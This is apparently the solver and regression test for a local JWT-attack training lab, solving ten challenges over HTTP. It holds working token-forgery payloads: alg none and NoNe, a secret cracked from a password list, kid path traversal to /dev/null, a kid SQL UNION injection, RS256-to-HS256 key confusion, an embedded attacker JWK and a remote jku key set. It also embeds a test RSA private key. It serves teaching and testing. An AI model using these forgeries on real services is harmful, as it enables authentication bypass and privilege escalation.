#!/usr/bin/env python3
"""Solves every challenge of the JWT lab the intended way, over HTTP only.

    python3 labs/jwt/tests/solve.py                  # all ten
    python3 labs/jwt/tests/solve.py radio tourbus    # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
Standard library only: the RSA signature is a few lines of big-number arithmetic.
"""
import base64
import hashlib
import hmac
import json
import os
import re
import secrets
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "jwt"
APP = os.environ.get("JWT_APP_URL", "http://127.0.0.1:8190")
EXPLOIT = os.environ.get("JWT_EXPLOIT_URL", "http://localhost:8191")
URLS = [APP, EXPLOIT]

web = Client(APP)
ME = {}

# The attacker's own RSA key (2048 bits, made for these tests and used for nothing else).
N = int(
    "92f6cf7861d3110a7a60f0e32364bde44cc2723ec8a4de522a78ca236324c5dfbc66928c8367a047a12298dac0f764f503d0"
    "c236d6f7f4116afcd4befb5f69afef2138302d3b1694829bd06d0c0416853a8f8f39e09ede0749711831a245d7513d6f2ae6"
    "99828d4ae24f49243347be27d3ed2b92f4db4a16035618b8367095d7d2bd87ade69f20adab7c61dd5b8e868b8b8687468770"
    "94653394e02bb990f2c4fc7f73b42819dd111b4ef59f1efdbce7af3baa3c791f61ca74225cbc049f11015d2d8be9261d6afc"
    "b33098f5db127db137cbdc357ba2c5e1b08d272e520557f162cff166e8ebde7266b4e1c3b105ad579462a590406768d1b012"
    "95a49b405fe7",
    16)
D = int(
    "29e4c57bb197335263546316bcae291b7d6e289711273e60f9ce7900e170481fe15af407ae25ca20e12435a296436fba109e"
    "5fdeb624f4a44a754c482cec23fa8d1651281a9caf7122523c75f968e8ea8da902d122e0e6b5f90f8e3007ec14d709c638da"
    "878419b6f1105cef3ed702b3e3cbc6121c4eaeaddbc19d4655ee7e281b43dad3e78e6f683f4fcac17efadab89b59922f8dd6"
    "0cdb827ae7fc984c407cb43e8c5a6a2b45375b688c6c83e73b5dd8407dd574401fc7cc259463b92918383e463d6e68bce1ba"
    "2faf72661db62373e6410979dfbb7ae189bbabab5f952815f22ea090d2f003911b22ffe748e073442d0a58f7c2208ad8acd6"
    "e7c8b063e671",
    16)
E = 65537


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def b64u(data):
    if isinstance(data, (dict, list)):
        data = json.dumps(data, separators=(",", ":")).encode()
    elif isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_decode(text):
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def parts(token):
    header, claims, signature = token.split(".")
    return json.loads(b64u_decode(header)), json.loads(b64u_decode(claims)), signature


def hs256(header, claims, key):
    signed = b64u(header) + "." + b64u(claims)
    key = key if isinstance(key, bytes) else key.encode()
    return signed + "." + b64u(hmac.new(key, signed.encode(), hashlib.sha256).digest())


def rs256(header, claims):
    """PKCS#1 v1.5 with SHA-256, signed with the attacker's key."""
    signed = b64u(header) + "." + b64u(claims)
    digest = bytes.fromhex("3031300d060960864801650304020105000420") + hashlib.sha256(signed.encode()).digest()
    size = (N.bit_length() + 7) // 8
    block = b"\x00\x01" + b"\xff" * (size - len(digest) - 3) + b"\x00" + digest
    return signed + "." + b64u(pow(int.from_bytes(block, "big"), D, N).to_bytes(size, "big"))


def my_jwk(kid="mine"):
    return {"kty": "RSA", "kid": kid, "use": "sig", "alg": "RS256",
            "n": b64u(N.to_bytes((N.bit_length() + 7) // 8, "big")), "e": b64u(E.to_bytes(3, "big"))}


def account():
    if not ME:
        ME["username"] = "solver_" + secrets.token_hex(4)
        reply = web.post("/join", {"username": ME["username"], "password": secrets.token_hex(8)})
        need(reply.url.endswith("/lobby"), "joining should end in the lobby, not on %s" % reply.url)
    return ME


def my_pass(room):
    """Asks a room for a member's pass and checks that it does not open the staff door."""
    account()
    web.post("/room/%s/pass" % room)
    token = next(c.value for c in web.jar if c.name == "gf_pass_" + room)
    refused = knock(room, token)
    need(refused.status == 403 and "member" in refused.text, "%s: a member's pass should be refused politely (HTTP %d)" % (room, refused.status))
    return token


def knock(room, token):
    return Client(APP).get("/api/%s/staff" % room, headers={"Authorization": "Bearer " + token})


def opened(room, token):
    reply = knock(room, token)
    found = FLAG_RE.findall(reply.text)
    need(reply.status == 200 and len(found) == 1, "%s: the staff door stayed shut (HTTP %d: %s)" % (room, reply.status, reply.text.strip()[:120]))
    return found[0]


def staff(claims):
    return dict(claims, role="staff")


# 1 ---------------------------------------------------------------------------------------
def listening():
    """The listening room reads the pass and never checks the signature: change the role, keep the rest."""
    header, claims, signature = parts(my_pass("listening"))
    return opened("listening", b64u(header) + "." + b64u(staff(claims)) + "." + signature)


# 2 ---------------------------------------------------------------------------------------
def swap():
    """The swap shelf accepts alg none: no signature at all."""
    header, claims, _ = parts(my_pass("swap"))
    need(knock("swap", b64u(header) + "." + b64u(staff(claims)) + ".AAAA").status == 401, "a wrong signature should be refused here")
    return opened("swap", b64u({"alg": "none", "typ": "JWT"}) + "." + b64u(staff(claims)) + ".")


# 3 ---------------------------------------------------------------------------------------
def mailing():
    """The mailing list refuses "none" and nothing else that spells it."""
    _, claims, _ = parts(my_pass("mailing"))
    refused = knock("mailing", b64u({"alg": "none"}) + "." + b64u(staff(claims)) + ".")
    need(refused.status == 401 and "Unsecured tokens are not accepted" in refused.text, "lower-case none should be refused")
    return opened("mailing", b64u({"alg": "NoNe", "typ": "JWT"}) + "." + b64u(staff(claims)) + ".")


# 4 ---------------------------------------------------------------------------------------
WORDS = ["secret", "password", "123456", "changeme", "gatefold", "vinyl", "letmein", "qwerty", "iloveyou", "princess",
         "dragon", "monkey", "sunshine", "master", "shadow", "football", "welcome", "admin", "s3cr3t", "jwt"]


def shop():
    """HS256 with a secret from any list of common passwords: crack it offline, then sign."""
    token = my_pass("shop")
    signed, signature = token.rsplit(".", 1)
    secret = next((w for w in WORDS if b64u(hmac.new(w.encode(), signed.encode(), hashlib.sha256).digest()) == signature), None)
    need(secret, "the shop's secret should be in the word list")
    header, claims, _ = parts(token)
    return opened("shop", hs256(header, staff(claims), secret))


# 5 ---------------------------------------------------------------------------------------
def archive():
    """The kid names the key file. /dev/null is a file too, and an empty one."""
    header, claims, _ = parts(my_pass("archive"))
    need(header.get("kid") == "2024-a.key", "the archive's pass should name its key file")
    need(knock("archive", hs256(dict(header, kid="nope.key"), staff(claims), "")).status == 401, "an unknown key file should be refused")
    return opened("archive", hs256(dict(header, kid="../../../../../../dev/null"), staff(claims), ""))


# 6 ---------------------------------------------------------------------------------------
def pressing():
    """The kid goes into a SQL query. A UNION makes the query return a secret of our choosing."""
    header, claims, _ = parts(my_pass("pressing"))
    broken = knock("pressing", hs256(dict(header, kid="x'"), staff(claims), "x"))
    need(broken.status == 401 and "Key lookup failed" in broken.text, "a quote in the kid should break the lookup")
    return opened("pressing", hs256(dict(header, kid="x' UNION SELECT 'zqx'-- -"), staff(claims), "zqx"))


# 7 ---------------------------------------------------------------------------------------
def boxoffice():
    """RS256 to HS256: the box office checks an HS256 pass with its public key as the secret."""
    header, claims, _ = parts(my_pass("boxoffice"))
    need(header["alg"] == "RS256", "the box office should sign with RS256")
    public = Client(APP).get("/room/boxoffice/public.pem").text
    need(public.startswith("-----BEGIN PUBLIC KEY-----"), "the public key should be there for anyone")
    return opened("boxoffice", hs256({"alg": "HS256", "typ": "JWT"}, staff(claims), public))


# 8 ---------------------------------------------------------------------------------------
def radio():
    """The pass carries the key that checks it. Sign with our key and put our key in the pass."""
    header, claims, _ = parts(my_pass("radio"))
    need("jwk" in header, "radio passes should carry a jwk")
    return opened("radio", rs256({"alg": "RS256", "typ": "JWT", "jwk": my_jwk()}, staff(claims)))


# 9 ---------------------------------------------------------------------------------------
def tourbus():
    """The pass says where the key set is. Host one of ours and point the pass at it."""
    header, claims, _ = parts(my_pass("tourbus"))
    need(header.get("jku", "").endswith("/room/tourbus/jwks.json"), "tour bus passes should point at the bus's key set")
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    saved = server.post("/_/save", {"path": "/jwks.json", "body": json.dumps({"keys": [my_jwk("mine")]}), "headers": "Content-Type: application/json"},
                        headers={"Accept": "application/json"})
    need(saved.status == 200, "the exploit server should store the key set (HTTP %d)" % saved.status)
    try:
        return opened("tourbus", rs256({"alg": "RS256", "typ": "JWT", "kid": "mine", "jku": EXPLOIT + "/jwks.json"}, staff(claims)))
    finally:
        server.post("/_/clear", headers={"Accept": "application/json"})


# 10 --------------------------------------------------------------------------------------
def backstage():
    """Nothing to forge. The fan club signs with the same key, prints any title, and backstage never reads the audience."""
    header, claims, _ = parts(my_pass("backstage"))
    for name, forged in (("alg none", b64u({"alg": "none"}) + "." + b64u(staff(claims)) + "."),
                         ("own jwk", rs256({"alg": "RS256", "jwk": my_jwk()}, staff(claims))),
                         ("public key as secret", hs256({"alg": "HS256"}, staff(claims), "x"))):
        need(knock("backstage", forged).status == 401, "backstage should refuse a pass forged with %s" % name)
    web.post("/fanclub/badge", {"title": "staff"})
    badge = next(c.value for c in web.jar if c.name == "gf_badge")
    badge_header, badge_claims, _ = parts(badge)
    need(badge_header.get("kid") == header.get("kid") and badge_claims["aud"] == "fanclub", "the badge should be a fan club token signed with the club key")
    return opened("backstage", badge)


CHALLENGES = [
    ("listening", listening), ("swap", swap), ("mailing", mailing), ("shop", shop), ("archive", archive),
    ("pressing", pressing), ("boxoffice", boxoffice), ("radio", radio), ("tourbus", tourbus), ("backstage", backstage),
]


# What must NOT work: a pass forged for one room must not open another.
def isolation():
    account()
    problems = []
    rooms = [slug for slug, _ in CHALLENGES]
    claims = {"iss": "gatefold/x", "sub": "nobody", "role": "staff", "iat": int(time.time()), "exp": int(time.time()) + 600}
    public = Client(APP).get("/room/boxoffice/public.pem").text
    web.post("/fanclub/badge", {"title": "staff"})
    badge = next(c.value for c in web.jar if c.name == "gf_badge")
    forged = {
        "listening": b64u({"alg": "HS256"}) + "." + b64u(claims) + ".AAAA",
        "swap": b64u({"alg": "none"}) + "." + b64u(claims) + ".",
        "mailing": b64u({"alg": "NONE"}) + "." + b64u(claims) + ".",
        "shop": hs256({"alg": "HS256"}, claims, "sunshine"),
        "archive": hs256({"alg": "HS256", "kid": "../../../../../../dev/null"}, claims, ""),
        "pressing": hs256({"alg": "HS256", "kid": "x' UNION SELECT 'zqx'-- -"}, claims, "zqx"),
        "boxoffice": hs256({"alg": "HS256"}, claims, public),
        "radio": rs256({"alg": "RS256", "jwk": my_jwk()}, claims),
        "backstage": badge,
    }
    for made_for, token in forged.items():
        for room in rooms:
            if room == made_for or (made_for == "swap" and room == "listening") or room == "listening":
                continue
            if knock(room, token).status == 200:
                problems.append("the pass forged for %s also opens %s" % (made_for, room))
    # the plant's SQL injection must not be a way to read the other rooms' secrets
    probe = hs256({"alg": "HS256", "kid": "x' UNION SELECT v FROM secrets-- -"}, claims, "x")
    if "no such table" not in knock("pressing", probe).text:
        problems.append("the pressing plant's key lookup can see the table of secrets")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
